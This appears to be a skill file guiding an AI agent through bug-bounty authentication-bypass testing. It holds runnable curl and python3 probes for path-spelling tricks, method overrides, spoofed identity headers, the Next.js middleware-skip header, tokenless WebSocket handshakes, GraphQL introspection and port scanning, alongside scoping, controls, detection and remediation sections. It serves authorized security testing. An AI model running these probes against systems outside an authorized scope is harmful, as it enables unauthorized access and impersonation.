---
name: auth-bypass
category: vulnerabilities
aliases: ["authentication_bypass", "forced_browsing", "missing_auth"]
description: Executable authentication-bypass procedure - map routes from bundles, schemas and archives, then test direct access, path normalization, method overrides, identity headers, router and version gaps, WebSocket handshakes, GraphQL fields and middleware skips with exact curl and python3 blocks, controls, false-positive traps, evidence bar and platform handoff.
depends_on: [authorization-semantics-review, auth-matrix-systematic]
---

# Authentication Bypass

An authentication bypass is a route that should require a session and does not. The check may be
missing, applied to the wrong router, skipped for a method, bypassed by a path spelling, or trusted
from a header. The bug is in the routing and middleware layers, not in the password.

The unit of testing is the route, not the page. A page can be a login shell while the API behind it
serves data; a UI can hide an export button while the handler stays mounted. This file tests whether
the request reaches the handler without the layer that should have authenticated it. Whether the
handler's authorization predicate is correctly written is `authorization-semantics-review`'s model,
and whether every role-by-endpoint cell was visited is `auth-matrix-systematic`'s; this file cites
both and does not restate them.

## Mechanism table: the assumption that breaks

| Shape | Example | Broken assumption | Control that isolates it |
|---|---|---|---|
| Missing check | A new route without the auth dependency | Every route added after the middleware is protected | The same handler through a protected sibling |
| Wrong router | Auth on `/api` but not `/api/v2` | The new prefix inherits the old policy | The v1 path with the same credentials |
| Path spelling | `/admin/`, `/ADMIN`, `/admin/.` | The edge and the router canonicalize identically | The canonical path, denied |
| Encoded slash | `/api%2fadmin`, `%252f` | Decoding happens once, in one layer | The decoded path, denied |
| Semicolon or matrix param | `/admin;.js` | Path parameters are stripped before matching | The path without the parameter |
| Method | `POST` allowed but only `GET` checked | The check covers all verbs | `GET`, denied |
| Identity header | `X-Forwarded-User` trusted | Only the proxy can set the header | The same request without the header |
| WebSocket | A separate handshake | The upgrade runs the same auth as HTTP | The handshake with a valid token |
| GraphQL | One endpoint, per-field authz | The field check exists for every field | A user field, allowed |
| Alternate channel | Another listener, port, host or service | Every door to the backend enforces the policy | The documented door, denied |
| Catch-all route | SPA fallback returns 200 for anything | A 200 means the handler ran | A random nonexistent path |

A bypass is a request that reaches the handler without the auth middleware. Nothing in the response
proves that by itself: both a login shell and an admin page can answer 200. The control is what
separates a bypass from a page.

## When this applies

- The app has an admin panel, an internal API, a debug route or a maintenance route.
- The frontend hides a route, but the API serves it, or the route appears in an old client.
- A reverse proxy or an API gateway authenticates some paths and not others.
- A route was added after the auth middleware, or a second router mounts later.
- The app supports API versioning, multiple hosts, multiple ports or multiple front ends.
- A WebSocket, a GraphQL endpoint or a server-sent event stream is separate from REST.
- A feature flag gates a route, or the route is reachable only in a non-production environment.

The variants are spellings of the same missing check: forced browsing to a hidden route, a path
traversal spelling, a case change, an encoding change, a method the guard does not cover, a header
the guard trusts. They are axes in one procedure, not separate classes.

## Layer and parser model

A request passes through layers, and each layer may spell the path differently:

1. Edge. CDN, WAF, gateway, reverse proxy.
2. Router. Path normalization, trailing slash, case, encoded separators.
3. Middleware. Auth, session, tenant, rate limit.
4. Handler. The business logic, which may call its own authorization.

A bypass is a request that reaches layer 4 without layer 3's decision. The path is parsed by several
layers, so the question is not "what path did I send" but "what path did each layer match". The
method is a separate check. The header is a trust boundary. The WebSocket upgrade is a separate
handshake. The GraphQL field is a separate authorization decision.

## Target signals

- A 302 to login for the UI but a 200 for the API behind it.
- A route in a JS bundle that the UI never links, or in an old client from an archive.
- An OpenAPI or GraphQL schema route that the UI does not call.
- A gateway rule for `/api/*` but not `/api/v2/*`.
- A `X-Forwarded-User`, `X-Auth-Request-User` or `X-Remote-User` header in traffic.
- A WebSocket endpoint that accepts a connection without a token.
- A feature flag or an environment name that enables an admin route.
- A catch-all SPA route: every unknown path returns 200 with the shell.
- A second hostname, port or internal listener for the same service.

## Probe matrix

Use a low-privilege account and a control route for every probe.

| Probe | Request | Control | What it proves |
|---|---|---|---|
| Direct | `GET /admin` | `/dashboard` | The route answers without a session |
| Case | `/Admin` | `/admin` | The router is case-sensitive but the guard is not |
| Slash | `/admin/` | `/admin` | The middleware matcher missed the variant |
| Dot | `/admin/.` | `/admin` | Normalization order differs |
| Semicolon | `/admin;.js` | `/admin` | Servlet path parameters are stripped late |
| Encoded | `/api%2fadmin` | `/api/admin` | Decoding order differs between layers |
| Version | `/api/v2/admin` | `/api/admin` | The gateway rule covers one version |
| Method | `POST /admin` | `GET /admin` | Only one verb is checked |
| Header | `X-Forwarded-User: <admin>` | No header | The app trusts a client-set identity |
| WebSocket | Connect without a token | Connect with one | The upgrade skips the check |
| GraphQL | An admin field | A user field | Field authorization is missing |

## Test 0: Scope, principals and the gate

Auth testing writes sessions and may trigger lockouts; read the policy and use only accounts you
own or accounts the program provides.

```bash
# platform: chain-building(vulnclass="auth-bypass") for the chain skeleton and the proof bar;
#   fall back to family="vulnerabilities" or text="<route description>" when the name misses.
# platform: program_intel(action="scope", platform="hackerone|bugcrowd", handle="<handle>")
#   then action="detail": many programs exclude authentication testing or rate limiting.
# platform: obsidra_test_account(action="plan"), then action="register" with max_accounts=2
#   so the bypass is shown from a controlled low-privilege identity.
```

```bash
# in-image: curl. Establish the control before probing: it must deny anon and allow the session.
BASE="https://<target>"
curl -s -o /dev/null -w 'control-anon %{http_code}\n' "$BASE/dashboard"
curl -s -o /dev/null -w 'control-session %{http_code}\n' \
  -H "Authorization: Bearer $LOW_TOKEN" "$BASE/dashboard"
```

Two identities are enough: a low-privilege account and a control route known to require auth. Write
down the control's expected answer before probing, so every later request has a reference.

## Test 1: Build the route inventory

The route inventory is larger than the UI. Read the current bundles, the schema, the archives and
the captured traffic.

```bash
# in-image: curl, rg, python3, jq
BASE="https://<target>"
curl -sL "$BASE/" -o /tmp/ab_index.html
rg -o "https?://[^\"']+\.js" /tmp/ab_index.html | sort -u > /tmp/ab_js.txt
mkdir -p /tmp/ab_bundles
while read -r src; do
  curl -s "$src" -o "/tmp/ab_bundles/$(basename "$src")"
done < /tmp/ab_js.txt
```

```python
python3 - <<'PY'
import glob, re
ROUTES = re.compile("[\"'`](/[A-Za-z0-9_][A-Za-z0-9_./:-]{2,60})[\"'`]")
HINTS = re.compile(r"admin|internal|debug|manage|console|export|billing|audit|config|v[0-9]")
found = set()
for path in glob.glob("/tmp/ab_bundles/*"):
    text = open(path, encoding="utf-8", errors="replace").read()
    for match in ROUTES.finditer(text):
        route = match.group(1)
        if HINTS.search(route):
            found.add(route)
for route in sorted(found):
    print(route)
PY
```

```bash
# the schema is an inventory: a route absent from the UI is still a route
for p in /openapi.json /swagger.json /v3/api-docs /api-docs /swagger/v1/swagger.json; do
  code=$(curl -s -o /tmp/ab_spec.json -w '%{http_code}' "$BASE$p")
  printf '%s %s\n' "$code" "$p"
  [ "$code" = "200" ] && break
done
jq -r '.paths | keys[]' /tmp/ab_spec.json 2>/dev/null | rg -i 'admin|internal|export|debug' || true
```

```bash
# platform: recon_run(source="wayback", target="<host>") recovers retired and alias routes;
#   js_pipeline(source="traffic") extracts routes and guards from captured bundles;
#   traffic_search(host="<host>") lists the API calls the UI actually made.
```

## Test 2: Direct access and the control response

```bash
# in-image: curl
BASE="https://<target>"
UA="Mozilla/5.0 (compatible; obsidra-auth-bypass)"
while read -r path label; do
  curl -s -A "$UA" -o "/tmp/ab_${label}.body" \
    -w "${path} %{http_code} %{size_download} %{redirect_url}\n" "$BASE${path}"
done <<'EOF'
/admin admin
/dashboard dashboard
/health health
/this-route-does-not-exist random
EOF
```

```python
python3 - <<'PY'
import glob, re
SHELL = re.compile(r'<form[^>]+password|name=["\']password|Sign in|Log in', re.I)
DATA = re.compile(r'"(id|email|role|admin|token)"\s*:')
for path in sorted(glob.glob("/tmp/ab_*.body")):
    text = open(path, encoding="utf-8", errors="replace").read()
    print(path, "bytes", len(text), "login_shell", bool(SHELL.search(text)),
          "json_fields", sorted(set(DATA.findall(text)))[:6])
PY
```

Interpretation: the random path is the catch-all control. If it returns the same 200 shell as
`/admin`, then the 200 proves nothing. A login shell is not a bypass. A JSON body with user or
configuration fields from an unauthenticated request is a candidate; the next step is the control
route with the low-privilege token, to show that the same data is protected elsewhere.

## Test 3: Path spelling and normalization

Send every variant through the same proxy a browser would use, then send the interesting ones
again on a raw socket, because HTTP clients normalize more than people expect.

```bash
# in-image: curl --path-as-is keeps dot segments and encoded separators byte for byte
BASE="https://<target>"
for p in /admin /admin/ /Admin /ADMIN /admin/. /admin/.. "/admin;.js" /admin%2f \
         /api%2fadmin /api/admin/../admin //admin /./admin /admin.json /api/v2/admin; do
  printf '%-24s ' "$p"
  curl -s --path-as-is -o /dev/null -w '%{http_code} %{size_download}\n' "$BASE$p"
done
```

```python
python3 - <<'PY'
import socket, ssl
HOST, PORT = "<target>", 443
PATHS = ["/admin", "/admin/", "/admin;.js", "/api%2fadmin", "/admin%2e", "/admin/..;/admin"]
for path in PATHS:
    ctx = ssl.create_default_context()
    with socket.create_connection((HOST, PORT), timeout=10) as sock:
        with ctx.wrap_socket(sock, server_hostname=HOST) as tls:
            request = f"GET {path} HTTP/1.1\r\nHost: {HOST}\r\nConnection: close\r\n\r\n"
            tls.sendall(request.encode())
            data = b""
            while True:
                chunk = tls.recv(4096)
                if not chunk:
                    break
                data += chunk
            print(path, data.split(b"\r\n", 1)[0].decode("latin-1"), len(data))
PY
```

Variants worth a second pass: double-encoded separators (`%252f`), a backslash separator, a
trailing dot or space, an extension appended to a protected handler (`/admin.css`), a matrix
parameter before the extension (`/admin;.css`), and a case variant on case-insensitive backends.
Every variant needs the canonical path denied as its control; a variant that answers 200 while the
canonical path 401s is the finding shape.

## Test 4: Method and override checks

```bash
# in-image: curl
BASE="https://<target>"
for m in GET POST PUT PATCH DELETE OPTIONS HEAD; do
  printf '%-8s ' "$m"
  curl -s -o /dev/null -X "$m" -w '%{http_code} %{size_download}\n' "$BASE/admin"
done
curl -s -o /dev/null -X POST -H 'X-HTTP-Method-Override: GET' \
  -w 'header-override %{http_code}\n' "$BASE/admin"
curl -s -o /dev/null -X POST -d '_method=GET' \
  -w 'form-override %{http_code}\n' "$BASE/admin"
```

A 405 is a control. A method that was never checked can reach the same handler: compare the body of
the allowed verb with the body of the canonical protected verb, not just the status. An `OPTIONS`
that discloses `Allow` narrows the list. Include `HEAD`, because a head response can leak the length
of protected content while the body is discarded.

## Test 5: Identity header trust

```bash
# in-image: curl
BASE="https://<target>"; ADMIN="admin@example.com"
for h in "X-Forwarded-User: $ADMIN" "X-Auth-Request-User: $ADMIN" \
         "X-Remote-User: $ADMIN" "X-Forwarded-Email: $ADMIN" \
         "X-Forwarded-Preferred-Username: $ADMIN" "X-User: $ADMIN"; do
  printf '%-52s ' "$h"
  curl -s -o "/tmp/ab_h.body" -H "$h" -w '%{http_code} %{size_download}\n' "$BASE/admin"
  rg -c -F "$ADMIN" /tmp/ab_h.body >/dev/null 2>&1 && echo "  identity echoed in body"
done
```

The control is the same request with the header removed. Two more header families are worth one
request each: request-URI override headers (`X-Original-URL`, `X-Rewrite-URL`, `X-Forwarded-Prefix`)
sent to an allowed path, and a proxy chain header (`X-Forwarded-For: 127.0.0.1`) used to reach an
IP-gated route. A header the edge strips produces the control answer, which is the correct negative.

## Test 6: Router, version, host and listener gaps

```bash
# in-image: curl, httpx, nmap
BASE="https://<target>"
for p in /api/v1/admin /api/v2/admin /api/admin /internal/admin /console /actuator \
         /api/private/admin /admin /debug; do
  printf '%-24s ' "$p"
  curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "$BASE$p"
done
```

```bash
# host-based routing: the same address may route on Host
BASE="https://<target>"
for h in api admin internal staging; do
  printf '%-12s ' "$h"
  curl -s -o /dev/null -H "Host: $h.<domain>" -w '%{http_code} %{size_download}\n' "$BASE/admin"
done
```

The gateway rule is part of the route: a rule for `/api/*` that misses `/api/v2/*` is a real bypass
only when the version handler is the same backend. Confirm by comparing the response with the
documented v1 call. Alternate ports and internal listeners belong here too: `httpx -u <host>` lists
the reachable services, and `nmap -p- --open <host>` is the inventory source; a listener that
answers the same handler without the auth layer is the alternate-channel shape.

## Test 7: Alternate channel, WebSocket

```bash
# in-image: curl, python3
BASE="https://<target>"
KEY=$(head -c 16 /dev/urandom | base64)
curl -s -i -N --max-time 5 \
  -H "Connection: Upgrade" -H "Upgrade: websocket" \
  -H "Sec-WebSocket-Key: $KEY" -H "Sec-WebSocket-Version: 13" \
  "$BASE/ws" | head -20
```

```python
python3 - <<'PY'
import base64, os, socket, ssl
HOST, PORT, PATH = "<target>", 443, "/ws"
key = base64.b64encode(os.urandom(16)).decode()
ctx = ssl.create_default_context()
with socket.create_connection((HOST, PORT), timeout=10) as sock:
    with ctx.wrap_socket(sock, server_hostname=HOST) as tls:
        req = (f"GET {PATH} HTTP/1.1\r\nHost: {HOST}\r\nUpgrade: websocket\r\n"
               f"Connection: Upgrade\r\nSec-WebSocket-Key: {key}\r\n"
               "Sec-WebSocket-Version: 13\r\n\r\n")
        tls.sendall(req.encode())
        head = tls.recv(4096).split(b"\r\n\r\n", 1)[0]
        print(head.decode("latin-1"))
PY
```

A 101 without a token is the handshake gap. The data proof is the next message: send one frame the
client would send for the account's own resource and read the first server frame; a frame carrying
another account's or an admin channel's data is the finding. A 401 or a 403 is the control. Do not
subscribe to destructive channels; one read-only message is enough.

## Test 8: GraphQL field authorization

```bash
# in-image: curl, jq
BASE="https://<target>"
curl -s -H 'Content-Type: application/json' \
  -d '{"query":"{__schema{queryType{fields{name}}}}"}' "$BASE/graphql" \
  | jq -r '.data.__schema.queryType.fields[].name' | head -40
curl -s -H 'Content-Type: application/json' -H "Authorization: Bearer $LOW_TOKEN" \
  -d '{"query":"{ adminUsers { id email } }"}' "$BASE/graphql" | head -c 400
```

One endpoint, many authorization decisions. Call the candidate field with the low-privilege token,
then with the anonymous session, and compare with a field the UI shows to that role. When
introspection is disabled, the queries in the JS bundle are the schema: extract them the same way
Test 1 extracts routes. The finding is data or an action from the field, not the existence of the
field.

## Test 9: Middleware and static-rule skips

```bash
# in-image: curl
BASE="https://<target>"
# framework-internal header: a middleware matcher that trusts it can be skipped
curl -s -o /dev/null -H 'x-middleware-subrequest: middleware' \
  -w 'next-middleware %{http_code}\n' "$BASE/admin"
# static-file routes often sit in front of the auth middleware
for p in /admin.css "/admin;.css" /admin/.json /admin%20 "/admin/..;/admin"; do
  printf '%-22s ' "$p"
  curl -s --path-as-is -o /dev/null -w '%{http_code} %{size_download}\n' "$BASE$p"
done
```

A static handler that serves the protected response is the finding; a static handler that serves a
404 is the control. Middleware skips are framework-specific: read the middleware configuration in
the bundle or the build output, then check which paths the matcher excludes.

## Deployment matrix

| Stack | Behavior | Practical difference |
|---|---|---|
| Express | Middleware order | A route registered before the auth middleware is public |
| Django | `login_required` per view | A new view that forgot the decorator is public |
| Rails | `before_action` | A controller that skips the callback is public |
| Spring | Security filter chain | A path matcher that misses a spelling or version is public |
| Nginx | `location` blocks | A prefix that does not match the request falls to the default handler |
| Envoy | Route match | A version or host route with no auth filter is open |
| Next.js | Middleware matcher | An API route excluded from the matcher is open |
| ASP.NET | `[Authorize]` per controller or action | A new controller without the attribute is public |
| Apache | `<Location>` versus `<Directory>` | A rule that keys on a different spelling does not apply |

The stack tells you where to look, not which request to send. The request comes from the route
inventory and the probe matrix.

## Decision tree

```text
A route the UI protects answers a request without a session
|
+-- Is the control route also open?
|     +-- yes -> the whole edge is unauthenticated; report that, not one route
|     +-- no  -> the bypass is route-specific; continue
|
+-- Does the response carry a login shell or an SPA catch-all body?
|     +-- yes -> not a bypass; the handler did not run (compare with a random path)
|     +-- no  -> continue
|
+-- Which axis moved when the route opened?
|     +-- spelling        -> Test 3; record the layer that normalized differently
|     +-- method          -> Test 4; record the verb and the override header
|     +-- identity header -> Test 5; record the header and its control
|     +-- router/host     -> Test 6; record the version, host or listener
|     +-- handshake       -> Test 7; record the upgrade and the first frame
|     +-- GraphQL field   -> Test 8; record the field and the low-privilege call
|     +-- middleware rule -> Test 9; record the matcher and the excluded path
|
+-- Does the response carry data or an action the low-privilege account cannot get elsewhere?
|     +-- yes -> report with the data or the action as the impact
|     +-- no  -> the route is reachable but empty; it is a hardening note unless chained
|
+-- Can the same bar be shown with a fresh session?
      +-- yes -> finding
      +-- no  -> cache, stale session or prior login; treat as a false positive until isolated
```

## Validation

A triager accepts this class only with:

1. The exact request and the route, including method, path spelling and headers.
2. A control request with a low-privilege token that is denied, plus the catch-all control.
3. The data or the action the route performs, quoted.
4. The auth layer that should have run, named as far as the observable configuration allows.
5. The version and the environment.
6. A repeat with a fresh session, after clearing cookies, to rule out a cached or inherited session.

A 200 on `/admin` is not enough if the page is a login shell. Show the data or the action.

## False positives

- The page is a login shell: a 200 with a login form is not a bypass.
- The route is public by design: a health check, a status page or public documentation.
- The gateway blocks it: a 403 is the control.
- The data is empty: a route that returns an empty list is not a leak.
- The method is not allowed: a 405 is the control.
- The header is stripped: a proxy that removes the header is the control.
- The SPA catch-all: an unknown path returns the shell, so the shell is not proof.
- A cached response from a previous authenticated request; a cache-buster separates it.
- A feature flag: the route returns 404 consistently until the flag is enabled for the tenant.
- A stale session from before a permission change; a fresh session is the control.

## Chain to impact

| Chain | Steps | Ceiling |
|---|---|---|
| Admin route -> user list | Read PII, then reset a password | Account takeover |
| Internal API -> configuration | Read a key, then use it against the cloud or the mailer | Infrastructure access |
| Header -> impersonation | Set the proxy header, act as the admin | Full admin, no credential needed |
| WebSocket -> live data | Subscribe to another tenant's events | Cross-tenant disclosure |
| GraphQL -> admin mutation | Call a field the UI hides | State change without the role |
| Route -> credential store | Read a token or connection string | Pivot to another system |
| Version gap -> admin API | Use the older or newer prefix with the same session | Foothold for a chain |

This class does not always reach RCE. The route's function decides the ceiling, and the report
states the data or action actually shown.

## Evidence bar

- The request and the response, raw, with status, length and the relevant body excerpt.
- The control request and its response, captured in the same window and from the same client.
- The data or the action, quoted, or the state change shown with a second read.
- The route, its spelling, the method and the version.
- The environment and the auth layer that should have run.
- The fresh-session repeat, or the reason the session could not be refreshed.
- Nothing from another account that the program did not authorize you to read.

## Detection engineering

- A 200 on an admin path from an unauthenticated address.
- A request with a path variant of an admin route: semicolon, dot, encoded separator, case.
- A header-based login from the internet address space.
- A version or host path that bypasses the gateway's auth rule.
- A WebSocket connection without a token.
- A GraphQL admin field called by a low-privilege token.

## Remediation

- Apply auth at the router level, not per route, and fail closed for unregistered routes.
- Canonicalize the path before routing, once, and use the canonical form in every layer.
- Reject unknown methods, and make the method part of the authorization decision.
- Trust identity headers only from the proxy, and strip them at the edge.
- Keep version and host parity: every listener enforces the same policy.
- Put admin routes behind a separate gateway or listener.
- Add a test for each path variant and each alternate channel.

## Case shapes

- New route: an export route added without the auth dependency.
- Version: `/api/v1` is protected and `/api/v2` is not.
- Path: `/admin;.js` reaches the admin handler.
- Header: the app trusts `X-Forwarded-User` from the internet.
- WebSocket: the handshake does not check the token.
- GraphQL: an admin field is callable from a low-privilege token.
- Middleware: a framework-internal header skips the only auth layer.

## Checklist and limits

1. Map the routes from the bundles, the schema and the archives.
2. Test each path variant against its canonical control.
3. Test the method and at least one override.
4. Test the identity headers and the URI override headers.
5. Test the version, host and listener gaps.
6. Test the WebSocket handshake and the GraphQL fields.
7. Record the data or the action, the route and the version.

One route is enough. One data read is enough. One action is enough. One header is enough. One
WebSocket is enough. The point is a demonstrated effect, not a volume of variants.

When not to use: the route is public by design, the program excludes auth testing, the only route is
a health check, the only account has no data, or the app is static with no auth.

## Field notes

- The route is the unit, not the page.
- The path is parsed by several layers, and each may normalize differently.
- The method is a separate check.
- The header is a trust boundary.
- The WebSocket is a separate handshake.
- The GraphQL field is a separate authorization decision.

## Lab

Practise the variants against a local app with a public route and an admin route before touching a
target. A small server with an auth middleware and a catch-all is enough.

```python
python3 - <<'PY'
from http.server import BaseHTTPRequestHandler, HTTPServer
class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        protected = self.path.startswith("/admin") and self.headers.get("X-Auth") == "low"
        if self.path.startswith("/admin") and not protected:
            self.send_response(401); self.end_headers(); self.wfile.write(b"auth required"); return
        self.send_response(200); self.end_headers()
        self.wfile.write(b"admin panel" if self.path.startswith("/admin") else b"public")
HTTPServer(("127.0.0.1", 8080), Handler).serve_forever()
PY
```

```bash
# in-image: curl. The canonical path must be the control for every variant.
curl -s -o /dev/null -w 'canonical %{http_code}\n' http://127.0.0.1:8080/admin
curl -s -o /dev/null -w 'with-auth %{http_code}\n' -H 'X-Auth: low' http://127.0.0.1:8080/admin
curl -s -o /dev/null -w 'variant   %{http_code}\n' http://127.0.0.1:8080/admin/
```

## Platform execution path

1. `chain-building` with `vulnclass="auth-bypass"` before the first probe, for the chain
   skeleton and the proof bar; fall back to `family="vulnerabilities"` or `text` with the route
   description when the name does not resolve.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm the host is in scope
   and auth testing is not excluded; `action="detail"` for the restriction rows.
3. `js_pipeline` with `source="traffic"` (or `source="run"` for bundles downloaded by hand) to
   extract routes, guards and storage flags from the frontend before testing any path.
4. `recon_run` with `source="wayback"` or `"commoncrawl"` and the exact `target` host to recover
   retired and alias routes that the current client no longer calls.
5. `traffic_search` with `host` and `contains` (or `body_contains`) to find the real API call and
   its baseline; `traffic_get` with the row `id` for the raw pair, `traffic_blob` with the `hash`
   when a body was truncated. Reuse captured traffic before replaying.
6. `obsidra_test_account` for the low-privilege identity: `action="plan"`, then `action="register"`
   with `max_accounts=2`, `action="email_check"` for a verification mail if the app requires one,
   and `action="delete"` when the engagement ends. Use only accounts you own.
7. `browser_session` when the app is SPA-only or the session lives in storage: `action="open"`,
   `action="navigate"`, `action="checkpoint"` and `action="screenshot"` for the evidence, and
   `action="har"` when the console was driven outside the platform.
8. `insert_assets` for the route once a live check shows it exists: `url` plus the upper-case
   `method`; insertion auto-scopes the host it is given, so a host outside the task scope stays in
   a fact.
9. `record_fact` once per probe row: `summary` is the verdict (bypass with data, reachable but
   empty, denied with control), `detail` carries the route, variant, method and status, `evidence`
   is the one line with the request pair and the data marker, `confidence` is `observed` or
   `inferred`. Batch the negatives in `facts[]`.
10. `report_finding` with `vulnclass="auth-bypass"`, a `name` that is class plus route plus variant
    within 96 characters, `severity`, `summary`, `evidence` (request, control, data or action),
    `description` (the layer that did not run, in deliverable prose), `impact`, `remediation`,
    `asset_ids`, `intent_id`, and `traffic_refs` with roles `baseline`, `proof`, `verification` and
    `supporting`.
11. `bind_finding_traffic` with the standalone `finding_id` returned by `report_finding` and the
    verified `traffic_refs`, then `get_finding_traffic` and `update_finding_report` with the
    `evidence_version` actually read.
12. `list_findings` or `list_task_findings` before filing: one root cause, one finding, with route
    and verb variants as a coverage matrix.
13. `honeypot_check` before trusting an easy allow on an unfamiliar host; `update_finding_escalation`
    and `confirm_finding_escalation` when the route reaches credentials or another tenant;
    `prove_goal` or `goal_met` only when the data or action is shown, not when a path answers 200.

## Corpus basis

Most records below are in the enforcement-path-divergence family (MF02 in
`WRITEUP-CORPUS-stats.json`); `synack-017` is the authentication-logic record of the same class
(G02), cited here for its route observations. Ids are rows in `WRITEUP-CORPUS.jsonl`. Several are
also cited by `authorization-semantics-review`; that file reads the predicate, this one reads the
route, and the two should be cited together rather than merged.

| Id | What it establishes here |
|---|---|
| `given-001` | A deprecated client is not a route inventory: the server still answers handlers the current UI dropped. Test 1 starts from old clients and archives for this reason. |
| `synack-017` | Five bypasses in one place: a refresh endpoint issued a token from a body username with no old token, a redirect body carried authenticated data, an unlinked portlet reached the login surface, JWT validation checked signature only, and a client-supplied login XML type attribute chose how the credential was verified. Check placement, not password strength. |
| `synack-044` | Many front ends over one backend, each with hand-rolled auth; an empty custom header was accepted, an invalid-signature JWT was accepted when the username header matched, and path trimming (`/MaterialCN.API/` to `/MaterialCN/`) reached a sibling app. The alternate-router shape behind Test 6. |
| `synack-009` | Authorization was enforced at a different layer than the attacker used: the base directory checked entitlement but sub-paths did not, and forced browsing crossed a paid gate. Route granularity is the unit. |
| `synack-050` | CrushFTP: request-handling order let an unauthenticated request win a race into admin access, and legacy source revealed the admin command values. The auth decision is a position in the request pipeline, which is why Test 0 writes the response contract down first. |
| `vendor-021` | An ALB rule chain exposes the same target through a weaker rule, another listener, or the origin directly. The protected-looking rule is not the only door, which is Test 6's alternate channel. |
| `vendor-029` | Authorization was enforced by one listener and not its twin, so a revoked client certificate still authenticated over gRPC. The alternate-channel control is the documented listener. |
| `vendor-032` | Next.js middleware, often the only auth layer, was skipped with a client-set framework-internal header. Test 9's middleware skip and the reason the matcher is read before probing. |

Public program reports from before this corpus are not cited with an id; the CWE anchors below are
the stable references: CWE-862 missing authorization, CWE-288 authentication bypass using an
alternate path or channel, CWE-436 interpretation conflict, and OWASP WSTG-ATHN-04 testing for
bypassing authentication schema.

## Pro tips

1. Diff bodies, not statuses. Save every response to a file and compare the body markers, because a
   200 login shell and a 200 admin page share a status.
2. Always send a random nonexistent path in the same round: it is the catch-all control, and it
   decides whether any 200 is meaningful.
3. Test through the same proxy and hostname the browser uses; a direct-to-origin response may skip
   the edge layer that the bypass is about.
4. One variant at a time, with the canonical control in the same command block, so the diff cannot
   be attributed to timing or session.
5. A redirect can leak: a 302 whose body contains the authenticated page is a finding when the data
   is there (the refresh-endpoint and redirect cases in the corpus).
6. Do not brute force admin paths. Derive the inventory from bundles, schemas, archives and traffic.
7. Keep the cookie jar clean and re-authenticate between claims; a cached response or an inherited
   session is the most common self-inflicted false positive.
8. Record each negative with its control, so the next worker does not repeat the matrix.
9. The report names the layer that did not run. "The gateway rule misses `/api/v2`" is actionable;
   "auth is broken" is not.
10. When the route answers without a session but with no data, state that boundary honestly and
    chain it only if the chain is real.

## Boundaries and stop rules

- Authorization predicate semantics, default-state passes, self-asserted identity, prefix grants
  and route shadowing are `authorization-semantics-review`'s. This file proves the route is
  reachable; do not re-derive the predicate here.
- Role-by-endpoint coverage is `auth-matrix-systematic`'s. Use its matrix for breadth; this file
  supplies the route-observation half.
- JWT validation internals are `authentication-jwt`'s; OAuth and SAML flow bugs belong to the
  identity-protocol skills. A signature-only JWT check is cited here as a route-level observation,
  not re-tested.
- Destructive actions are out of scope when a read proves the same boundary. One read is enough.
- Do not test a program that excludes authentication testing, and do not trigger account lockouts
  or password resets as a probe.
- No credential stuffing, no password spraying, no login brute force. The bug is the missing check,
  not the secret.
- One root cause, one finding, with route and verb variants as a coverage matrix.
- Stop when the control denies, the variant answers, and the data or action is shown with a fresh
  session. Do not keep probing a closed predicate.

## Summary

Authentication bypass is a routing and middleware failure: a request reaches a handler that should
have required a session. Map the routes from the client artifacts and the schema, then move one axis
at a time: spelling, method, identity header, version or host, alternate channel, WebSocket,
GraphQL field, middleware rule. Every probe needs its canonical control and the catch-all control,
because status codes lie and login shells return 200. Prove the data or the action, repeat with a
fresh session, name the layer that should have run, and leave the predicate model to
`authorization-semantics-review` and the role matrix to `auth-matrix-systematic`.
